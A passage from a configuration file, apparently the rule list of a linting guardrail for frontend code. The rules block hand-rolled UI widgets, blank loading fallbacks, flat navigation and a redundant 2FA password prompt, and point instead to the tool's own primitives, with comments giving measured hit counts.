            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.stories.*", "*.min.js", "*.d.ts",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // fe-unbounded-remote-list accepts `fetchNextPage` as proof the list is bounded, so a
        // "Load more" button satisfied it. This is the other half: the page has to arrive by itself.
        stage: "diff",
        fileCheck: "fe-load-more-button",
        message: "This button makes the user click to get the next rows. Load the next page by itself as the end of the list comes near: `enigma add virtual-list` (@enigmax/primitives) does it by cursor with the rows windowed, or observe a sentinel after the last row with an IntersectionObserver whose root is the container that scrolls. Keep a button only as the retry after a page fails, or as a fallback beside the automatic trigger. A toggle that expands text in place carries `aria-expanded` and is not this. Mark the line `enigma:allow-load-more` when the user must be able to stop (a footer they have to reach) and say why (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-virtual-list-hand-rolled",
        label: "Windowed lists come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // A primitive is only finished when its guardrail exists (primitives.md): without it an
        // agent keeps writing `Math.floor(scrollTop / rowHeight)` and the package changes nothing.
        // MEASURED over 8393 source files of references/repos + packages + apps: 0 findings (the
        // signature needs the divisor to be a row/item/line/cell size, so scroll-progress math
        // like `scrollY / scrollHeight` never matches), both synthetic shapes caught.
        stage: "diff",
        fileCheck: "fe-virtual-list-hand-rolled",
        message: "A windowed list written by hand (the first row computed from scrollTop / a row height). What it misses every time: rows of real, different heights (a fixed height clips or gaps the moment a row wraps), the jump when a row above the viewport is measured, the MEMORY window (every fetched page stays in memory, so an hour of scrolling kills the tab on a phone), pages fetched by cursor as the viewport nears them and refetched after being dropped without the scrollbar shrinking, and the position restored on the way back. `enigma add virtual-list` (@enigmax/primitives) is all of it, measured against a million rows. Mark the line `enigma:allow-hand-rolled-virtual-list` when the windowing genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-page-await-no-boundary",
        label: "Server route streams its shell before its data",
        files: ["page.tsx", "page.jsx"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The other half of the same report ("the data arrives inside the first HTML, which slows the
        // navigation down"). An awaited query in an async route component holds the WHOLE navigation:
        // the router has nothing to commit until it resolves, so the previous page stays on screen and
        // the app feels stuck. This was rejected as a rule once, when it was framed as "do not fetch on
        // the server" - a judgement call a regex cannot make, since a static page awaiting build-time
        // content is correct. Framed as "an async route that awaits a query declares a streaming
        // boundary" it is mechanical, and the fix is never wrong: a `loading.tsx` in the segment (or any
        // ancestor) or a <Suspense> around the data region both let the shell paint immediately.
        // MEASURED over 1127 route files / 159 async route components: 11 candidates, 7 already covered
        // by a loading.tsx up their segment chain, 4 route files - reported at 5 anchors, since every
        // awaited query gets its own.
        stage: "diff",
        fileCheck: "fe-page-await-no-boundary",
        message: "This route awaits its data before it returns anything, so the navigation blocks for the whole query: the router holds the old page on screen until the query resolves, and the data ships inside the first HTML instead of the shell shipping first. Give the segment a streaming boundary - add a `loading.tsx` beside this page (the shell paints at once and this subtree streams in), or wrap only the data-dependent region in <Suspense> with a skeleton fallback and keep the awaited call inside it. Where the view is interactive anyway, let the client component own the request and render from the cache first. Mark the line `enigma:allow-blocking-page` when the page must not commit until the data is known (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-lazy-blank-fallback",
        label: "Code that loads on demand draws the screen's frame while it downloads",
        files: ["*.tsx", "*.jsx"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The navigation half of "the app never feels instant": the data rules all held, and the
        // screen was still blank first, because the CODE for it arrived through a lazy mount that
        // rendered nothing until the chunk landed - `<Suspense fallback={null}>`, a `next/dynamic`
        // `loading: () => null`, or a hand-rolled `import().then(setModule)` + `if (!Module) return null`.
        // Each is a blank gap before the data skeleton even starts, on every navigation. The fix is
        // never wrong: a fallback shaped like the screen (or the route's own loading frame), and the
        // chunk prefetched on intent so the fallback is rarely seen at all.
        // DIFF stage: `fallback={null}` is common in existing code around tiny lazy widgets, which is
        // exactly the backlog an edit-stage rule would re-report forever.
        stage: "diff",
        fileCheck: "fe-lazy-blank-fallback",
        message: "This screen's code loads on demand and renders NOTHING until the download finishes, so every navigation shows a blank gap before the page (and its data skeleton) even appears. Give the lazy boundary a fallback that draws the screen's frame - the same layout, headings and region skeletons the screen draws - and prefetch the chunk on intent (hover/focus of the link, or the router's prefetch) so it is usually already loaded. Split per screen rather than one bundle for the whole area, so a navigation downloads only what it shows. Mark the line `enigma:allow-blank-fallback` when the lazy piece is genuinely invisible until loaded (a decorative widget, an off-screen dialog body) (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-skeleton-over-static-copy",
        label: "A loading frame draws the copy it already knows",
        files: ["*.tsx", "*.jsx"],
        excludeFiles: ["*.test.*", "*.spec.*", "*.stories.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The report the scope rules could not catch: "pages like Downloads are all skeleton on entry
        // when almost everything shown is static". The frame was a placeholder shaped like the page,
        // which every other rule accepts, with a grey bar where the title goes. MEASURED over 18545
        // distinct non-test UI files: 19 hits, all genuine. DIFF stage: those 19 are a standing backlog.
        stage: "diff",
        fileCheck: "fe-skeleton-over-static-copy",
        message: "This loading frame greys out the whole screen, the title included, so the page feels slower than it is: everything it draws is a placeholder. The title, description, tabs, field labels, column headers, filters and button text do not depend on the request - draw them as themselves, in their final position, and put a placeholder only where a value from the response goes (the rows, the numbers, the record's fields). A skeleton shaped like the whole page is still a whole-page skeleton. Mark the line above `enigma:allow-static-skeleton` when the screen genuinely shows nothing that is known before the response (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-nav-flat-list",
        label: "A long sidebar is grouped into labelled sections",
        files: ["*.tsx", "*.jsx", "*.ts", "*.js", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The report: a sidebar of fourteen screens in one flat column, "nothing is found fast,
        // uncomfortable and overwhelming". The skill already said to group past seven entries, and
        // the model skipped it, because a skill is read when it happens to be. A nav list is a
        // literal in one file - an array of {label, href} or a run of links inside a <nav>/Sidebar -
        // so the count and the absence of any grouping signal are both file-local.
        // DIFF stage: an existing flat nav is somebody's standing layout; the one a turn writes or
        // grows is the one to stop. MEASURED over 121520 non-test source files: 6 files, every one a
        // flat nav of 9-18 entries; the one false positive found (a hub page of cards whose doc
        // comment said "sidebar") is why the nav signal is read from code lines only.
        stage: "diff",
        fileCheck: "fe-nav-flat-list",
        message: "This navigation lists more than eight destinations in one flat column with no labelled groups, so the user has to read the whole list every time to find a screen and the sidebar reads as noise. Group the entries into labelled sections by what the user is doing (daily work, reports, setup), order the groups and the entries by how often they are used (never alphabetically), give every entry an icon, keep account/settings apart at the bottom, and add a command palette past about a dozen. Mark the list `enigma:allow-flat-nav` when it genuinely is not navigation (frontend-policy, Navigation Is Structured).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-ai-elements-chat",
        label: "AI chat UI via AI Elements",
        files: ["*.tsx", "*.jsx"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**"],
        scope: "file",
        // A JSX file branching on a message role of "assistant" is hand-rolled AI chat UI. The role
        // value is what makes this precise: "user"/"admin"/"owner"/"member" are the RBAC vocabulary
        // and appear far more often than chat rendering does, so matching them would false-positive
        // on every permission check - "assistant" has no meaning outside an LLM conversation.
        // Measured over a real multi-repo corpus: 15 matching files, all genuine chat surfaces, 0 FP.
        // `absent` skips a file that already uses AI Elements or another established chat-UI kit.
        pattern: "\\.role\\s*===?\\s*[\"']assistant[\"']",
        flags: "",
        absent: "ai-elements|assistant-ui|@assistant-ui|copilotkit|@copilotkit|llm-ui|@nlux|nlux|@chatscope|chatscope",
        message: "Hand-rolled AI chat UI. Use AI Elements (https://elements.ai-sdk.dev/components) - `npx ai-elements@latest add conversation message prompt-input` copies the source into @/components/ai-elements/, so it stays editable with no runtime dependency. It already solves streaming, scroll-stick-to-bottom, markdown with unclosed code fences mid-stream, and reasoning/tool-call/citation panels. Needs React + Tailwind + shadcn/ui; on any other stack build natively instead (frontend-policy).",
        severity: "warn",
        skill: "frontend-policy",
    },
    {
        id: "fe-viewport-meta",
        label: "Responsive viewport meta tag",
        // Full HTML documents (a page/layout, not a fragment). Astro layouts own the <head>;
        // .vue/.svelte SFCs manage head via the framework, so they are not included. A head-fragment
        // file (Storybook preview-head.html, an injected partial) holds bare <meta>/<link> with NO
        // literal <head> tag, so it never matches the pattern either.
        files: ["*.html", "*.htm", "*.astro"],
        // EMAIL and PRINT/PDF docs are full <head> documents that OMIT viewport ON PURPOSE (mail
        // clients ignore it; print is fixed-width) - exclude those trees so they never flag.
        excludeFiles: ["**/dist/**", "**/build/**", "**/email/**", "**/emails/**", "**/mail/**", "**/mailer/**", "**/mailers/**", "**/pdf/**", "**/print/**"],
        scope: "file",
        // Fires on a web document that opens a <head> but never declares a viewport meta - the one
        // precise slice of "make it responsive": without it the page renders at desktop width on
        // mobile. `absent` skips the file when viewport is present OR when it is clearly an EMAIL
        // (mso- Outlook styles, an <!--[if mso]> conditional, -webkit-text-size-adjust reset, or MJML
        // <mj-*>) - emails legitimately have no viewport, so those must never be flagged. Together with
        // the path excludes this drives cross-stack false positives to ~zero.
        pattern: "<head[\\s>]",
        absent: "viewport|mso-|<!--\\[if\\s|-webkit-text-size-adjust|<mj-",
        message: "HTML document with a <head> but no responsive viewport meta. Add <meta name=\"viewport\" content=\"width=device-width, initial-scale=1\"> so the page is responsive on mobile instead of rendering at desktop width (frontend-policy).",
        // STAYS warn, and it was measured rather than assumed when its two siblings were flipped
        // to block: 571 candidate lines over 39316 files produce 145 findings - generated API
        // docs, framework error templates, sample apps and one-off report pages that are all genuine
        // matches and none of them anyone's current work. That is a legacy backlog, so a block
        // would fire on every unrelated edit to those files, which is exactly the cost the
        // ellipsis and password rules do NOT carry (0 findings each). Backlog, not precision and
        // not how bad the defect is, is what decides this severity.
        severity: "warn",
        skill: "frontend-policy",
    },
    // NOTE: there is deliberately no "a pinned sidebar needs its own scroll" rule, and no
    // "a URL in UI copy must be a link" rule, though both conventions were asked for. Neither
    // has a file-local signature this engine can read.
    //   - The sidebar defect is a RELATION between three declarations (pinned + height bound +
    //     overflow) that real stylesheets spread over several lines of one block, which a
    //     line-based scan cannot correlate; the Tailwind one-line form would be the exception,
    //     and the corpus (this repo, apps/web, references/repos) holds exactly two real
    //     sidebars, neither of them Tailwind - zero measured true positives, which is the same
    //     evidence that got the no-op-save rule rejected. It is also not a defect until the
    //     sidebar's content outgrows the viewport, so a rule would flag correct short ones.
    //   - The link one cannot tell COPY from DATA: a URL in a string is far more often an API
    //     endpoint, a default, or a docs reference in a comment than a piece of UI text, and
    //     nothing in the string says which. Both live in frontend-policy instead (Persistent
    //     Chrome Stays Put, Links In Copy Are Links).
    // NOTE: there is deliberately no "truncating flex item needs min-w-0" rule. It was written
    // and then removed after measuring it in a browser: per CSS Flexbox 4.5 a flex item's
    // automatic minimum size only applies while its computed overflow is visible, and Tailwind's
    // `truncate` sets overflow:hidden - so `flex-1 truncate` already shrinks and ellipsizes, and
    // the rule only ever flagged correct code. The real defect is an ANCESTOR flex/grid item with
    // visible overflow wrapping the truncating element, which spans two elements and so has no
    // single-line signature. It stays in frontend-policy as guidance rather than becoming a rule
    // that cries wolf. Three neighbours of it were measured over 9072 UI files and rejected for the
    // same reason - whether a value is BOUNDED is not in the line: `whitespace-nowrap` on a dynamic
    // value with no clipping (91 hits, and the majority are correct - dates, amounts, durations and
    // short type labels are exactly what nowrap is for), a fixed-width box holding an unclipped
    // value (207, same), and a translated string inside a hard box (10 candidates, about half of
    // them `sr-only` spans or an input placeholder where visual width does not apply). What IS
    // gateable is the CLIPPING half, below: the element that clips is the element that hides the
    // value, so it alone decides whether the user can still read it.
    {
        id: "fe-ellipsis-without-overflow",
        label: "Ellipsis needs overflow hidden",
        files: ["*.css", "*.scss", "*.sass", "*.less", "*.styl", "*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "*.min.css",
            "**/tests/**", "tests/**", "**/__tests__/**", "__tests__/**",
            "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**",
            "**/node_modules/**", "node_modules/**",
        ],
        scope: "file",
        // text-overflow only applies to a box that actually overflows, so ellipsis without an
        // overflow value does nothing at all - the text just spills. The absent set covers the
        // CSS declarations and the Tailwind utilities that provide it; note it cannot simply be
        // "overflow", which would match the text-overflow property on this very line.
        pattern: "^(?!.*enigma:).*text-overflow\\s*:\\s*ellipsis",
        // Only things that actually PROVIDE the missing overflow value. Tailwind's `truncate`
        // does (it sets overflow-hidden); `text-ellipsis` does not - it is the ellipsis
        // declaration itself, so listing it would suppress the very case being flagged.
        absent: "overflow(?:-x|-y)?\\s*:\\s*(?:hidden|clip|auto|scroll)|overflow-hidden|overflow-clip|\\btruncate\\b|enigma:allow-inert-ellipsis",
        message: "text-overflow: ellipsis has no effect without an overflow value other than visible - the text overflows instead of being clipped. Add overflow: hidden (with white-space: nowrap for a single line), and keep the full value reachable via title or a tooltip (frontend-policy). Mark the line `enigma:` or add `enigma:allow-inert-ellipsis` to the file when the overflow value is set from another file (a shared utility class, an inherited base rule).",
        // BLOCK, and the reason is the fe-skeleton-loading lesson rather than the severity of the
        // defect: a warn exits 0, so runGuardrailsHook prints it where the model never reads it,
        // and the only channel that can carry a warning - the turn-end sweep - writes it into the
        // message only when a blocking finding fires in the same sweep, and never decides the exit
        // code itself. So the one gate for a defect the model keeps writing could report it but
        // never require the fix. Affordable here, and
        // this is the half that had to be measured, because there is no legacy backlog: measured
        // with this rule over 10253 UI files of the whole local corpus (this repo, apps, and every
        // sibling product repo on the machine), 116 candidate lines in 40 files carry the
        // declaration and NOT ONE of them is missing its overflow value. So it is a scaffolding
        // guard like db-sqlite-app-datastore and sec-password-identity-match: it fires when an
        // agent writes a new ellipsis, never on a project's existing stylesheets.
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-truncated-value-unreachable",
        label: "A clipped value keeps its full text reachable",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/dist/**", "dist/**", "**/build/**", "build/**", "**/.next/**", ".next/**", "**/node_modules/**"],
        scope: "file",
        // The half of variable-length text that HAS a signature. text-overflow.md records why the
        // layout half does not - the defect spans an ancestor and its child, and a rule written for
        // it flagged correct code and was deleted. Clipping is different: the element that clips is
        // the element that hides the value, so the question "can the user still read it?" is answered
        // by that element and its immediate wrapper, and nothing else.
        // DIFF stage, and not optional: hiding the value is what a clipped dynamic value does by
        // default - the great majority of the measured corpus's clipped values carry their text
        // nowhere - so an edit-stage rule would report a project's rows forever. The figures are in
        // text-overflow.md and are deliberately not repeated here.
        stage: "diff",
        fileCheck: "fe-truncated-value-unreachable",
        message: "This clips a value the user cannot recover: the text is ellipsised and the full string appears nowhere. A name, email, path or title is exactly the value someone needs in full, and the sample used while building is always short enough to hide the problem. Where the design system has a tooltip, wrap the element in it - that is the better answer. Otherwise give the clipping element a `title` attribute carrying the same value, written in this file's own binding syntax (`title={value}` in JSX, `:title=\"value\"` in Vue, `title={value}` in Svelte, `title=\"...\"` in plain HTML) - and where the value must be readable at a glance rather than on hover, let it wrap instead of clipping. Mark the line `enigma:allow-clipped-value` when the full value is already shown elsewhere on the screen (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-context-menu-hand-rolled",
        label: "Right-click menus come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // DIFF stage: a hand-rolled menu is one of the things a codebase already has, and the
        // rule has to name the one being written now rather than the backlog.
        stage: "diff",
        fileCheck: "fe-context-menu-hand-rolled",
        message: "A right-click menu written by hand. What is missing is never the panel, it is the long tail nobody writes on the first pass: the release of the press that OPENED the menu choosing whatever row it landed on, a submenu that closes while the pointer crosses a sibling to reach it (the way out of a submenu goes over them, so closing on the first crossing makes a nested menu unreachable), a panel that opens off the bottom or the right of the window instead of flipping, no Escape, no arrow keys, no Shift+F10 for anyone without a mouse, and a menu left behind when the page scrolls. `enigma add context-menu` (@enigmax/primitives) is all of that with a test each, plus shortcuts printed for the reader's platform, checkable rows, destructive rows, a filter once a level is long and submenus fetched on demand and cached - and it refuses to open at all when there is nothing to show. When the menu genuinely has to be your own, add an `enigma:allow-hand-rolled-menu` note to the file (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-selection-hand-rolled",
        label: "List selection comes from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-selection-hand-rolled",
        message: "A file-manager selection written by hand. Everyone already knows these rules from Explorer and Finder, which is exactly why the near-miss is so visible: a Shift+click measured from the last CLICK instead of the anchor leaves a trail of rows behind as it is dragged, a Ctrl+click that replaces instead of toggling throws the selection away, a range walks straight over a row that was not selectable, and the arrow keys, Ctrl+A and Escape usually never arrive at all. `enigma add selection` (@enigmax/primitives) is the whole model - anchor and cursor, Ctrl, Shift, Ctrl+Shift, select-all, invert, a rubber band, and arrow keys that extend from the anchor - with every shortcut rebindable, removable one at a time, or off altogether, and delete/rename/open reported as commands rather than performed. It ships no styles: `[data-selected]` and `[data-cursor]` are yours. When the model genuinely has to be your own, add an `enigma:allow-hand-rolled-selection` note to the file (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-color-picker-hand-rolled",
        label: "Colour pickers come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-color-picker-hand-rolled",
        message: "A colour picker written by hand. The one that always breaks is the hue: it is undefined at black, at white and at every grey, so re-deriving HSV from the field's RGB answers 0 and the rail snaps to red the moment the square is dragged into a corner - the hue has to be kept as state and carried through those cases. The rest of the tail is just as reliable: a hex parser that pads five digits into a colour nobody picked, `#rrggbbaa` written into a column that takes seven characters, no keyboard on either axis (there is no ARIA role for a 2D slider - `aria-valuetext` is what says what `aria-valuenow` cannot), a panel that opens off the bottom of the window, and `touch-action` left alone so the page scrolls under the finger that is dragging. `enigma add input` (@enigmax/primitives) is `<Input type=\"color\">`: a text field holding the canonical string - typed, pasted and submitted like any other value, instead of the operating system's own popup that `<input type=\"color\">` opens - with the square, the rails, presets and the screen eyedropper in a chunk that only a colour field downloads, and a baseline theme so the panel is not transparent boxes on the page. Mark the line `enigma:allow-hand-rolled-color-picker` when the picker genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-lightbox-hand-rolled",
        label: "Image viewers come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-lightbox-hand-rolled",
        message: "A lightbox written by hand: a picture in a dialog, a wheel that scales it, and a zoom kept as state. The tail is long and always the same. A wheel listener is PASSIVE by default, so every notch zooms the image and scrolls the article behind the backdrop with it. Scaling around the frame's centre slides whatever was under the pointer away from it, so zooming into a face means hunting for it again. Nothing bounds the pan, so a drag strands the picture off screen with no way back but closing. The dialog is left in the page rather than portalled, and the first ancestor with `overflow: hidden` clips it. Escape does not close it, the body still scrolls under it, and focus never returns to the image it was opened from. `enigma add image` (@enigmax/primitives) is `<Image>`: a press enlarges it and the wheel zooms around the cursor by default, with a drag to pan, a pinch on touch and the keyboard driving both - and the arrows, the strip of previews, a download menu and a discard action off until asked for. The viewer is its own chunk, fetched on intent, so a page of images nobody enlarges downloads none of it. Mark the line `enigma:allow-hand-rolled-lightbox` when the viewer genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-video-player-hand-rolled",
        label: "Video controls come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-video-player-hand-rolled",
        message: "Controls written by hand over a `<video>`. What follows is the same every time: `play()` returns a promise that REJECTS - no gesture yet, an autoplay policy, no source - and the unhandled rejection leaves the button saying pause over a video that never started; the state is kept in the component instead of read back from the element's own events, so anything else that plays or pauses it (the media keys, picture in picture, the operating system) desynchronises the bar; the scrubber is a div with a click handler rather than a slider a keyboard can drive or a screen reader can read; the buffered ranges are ignored, or read as `buffered.end(0)`, which reports a range nobody is watching; the clock changes width as it passes ten minutes and shoves every control along with it; the shortcuts fire while somebody is typing in a comment box; and fullscreen calls `requestFullscreen` on a container, which iOS Safari does not have at all. `enigma add video` (@enigmax/primitives) is `<Video>`, shaped after Plyr: the same control set and the same shortcuts, the element as the source of truth, and a theme restyled through `data-*` attributes. Mark the line `enigma:allow-hand-rolled-video-player` when the player genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "sec-2fa-reauth-prompt",
        label: "A credential just proven is not asked for again",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js", "*.py", "*.rb", "*.php"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "sec-2fa-reauth-prompt",
        message: "Turning 2FA on asks for the password the visitor typed a moment ago. Nothing is verified by asking: the session was established by that exact credential during sign-up or sign-in, so the answer is already known - and what the prompt teaches is that a password box can appear at any moment for no stated reason, which is the habit every phishing page relies on. The step that proves the factor works is the CODE from the authenticator, not the password. Re-authentication is a real control and this is not it: it belongs to a sensitive change on a session that is no longer FRESH, so record `authenticatedAt` when the session is created and treat it as fresh for 5-15 minutes; ask again only past that window, and prefer the second factor or a passkey over the password when you do. The actions worth guarding that way are changing the password or the email, disabling 2FA or removing a factor, regenerating recovery codes, issuing an API token, changing payout details and deleting the account. Mark the line `enigma:allow-2fa-password-prompt` where a policy genuinely requires the prompt (security-policy).",
        severity: "block",
        skill: "security-policy",
    },
    {
        id: "fe-select-hand-rolled",
        label: "Custom selects come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-select-hand-rolled",
        message: "A select written by hand. Replacing the native one is often right - it cannot hold an icon, a second line or a tag, and its popup is drawn by the OS - but what replaces it has to do everything the platform was doing for free, and the panel is the part that gets written. Missing every time: a typeahead (one letter walks the rows that start with it, a longer buffer refines), a disabled row that is listed and announced but that the arrow keys walk PAST rather than onto, a highlight that the pointer and the keyboard share (two highlights on screen is what makes Enter open the row the mouse is not on), a panel that measures before it opens instead of hanging off the bottom of the window, a hidden input so the form it sits in can actually submit the value, and a long list rendered a window at a time instead of 250 rows for the seven anybody sees. `enigma add select` (@enigmax/primitives) is all of it with a test each, plus a filter that turns itself on from the option count, multi-select with tags, and a baseline theme because an unstyled popup is transparent text lying on the page. Mark the line `enigma:allow-hand-rolled-select` when the listbox genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-native-select-over-primitive",
        label: "A project with the select primitive uses it",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-native-select-over-primitive",
        message: "A native <select> built from a list of data, in a file that already imports @enigmax/primitives. The hand-rolled listbox rule deliberately lets the native element through - it needs no role and a bad replacement is worse - but that carve-out is about projects with nothing better; this one HAS the better one installed. The native popup is drawn by the OS: it cannot carry an icon, a second line, a count or a tag, it cannot be searched however long the list gets, and no part of it takes the design system's styling. `Select` from `@enigmax/primitives/react/select` is the same control with a typeahead, a panel that measures before it opens, one highlight shared by pointer and keyboard, a filter that turns itself on past eight rows, and a hidden field so the form still posts. Mark the line `enigma:allow-native-select` where the native element is the right answer anyway - a short fixed list, a form that must work with no JavaScript, or a surface the primitive does not reach (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-radio-hand-rolled",
        label: "Radio groups come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.stories.*", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-radio-hand-rolled",
        message: "A radio group written by hand. A `role=\"radio\"` element with its own `aria-checked` has to rebuild everything the native input does: the arrow keys that move AND select and skip a disabled item, one Tab stop for the whole group that lands on the chosen item, the value a plain form posts, `required`, and the \"2 of 3\" a screen reader announces. A bare `<input type=\"radio\">` keeps those but draws the operating system's dot, and the heading, description and error are wired to it again by hand each time. `RadioGroup` from `@enigmax/primitives/react/radio-group` (`enigma add radio-group`) is native radios restyled: a heading that names the group, a description and an error announced with it, a second line per option, disabled options, a required mark, form reset, and horizontal rows that wrap. Mark the line `enigma:allow-hand-rolled-radio` when the group genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-native-title-tooltip",
        label: "Titles render through the tooltip layer",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.stories.*",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**", "**/emails/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**", "emails/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-native-title-tooltip",
        message: "A `title` in a project where every title is drawn as the browser's native tooltip: an unstyled grey box after about a second, different in every browser, never shown on keyboard focus, and the thing users report as the ugly rectangle. Keep the title - it is still the right attribute - and mount the tooltip layer ONCE so every title in the app renders as a styled tooltip: `<Tooltips />` from `@enigmax/primitives/react/tooltip` in the root layout or App, or `createTooltips()` from `@enigmax/primitives` in the base layout's script for Astro and plain pages (`enigma add tooltip`). After that this rule is silent for the whole project. A project with its own global tooltip layer marks it with `enigma:tooltip-layer`; a single title that must stay native takes `enigma:allow-native-title` on its line (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-raw-img-over-component",
        label: "A project with an image component uses it",
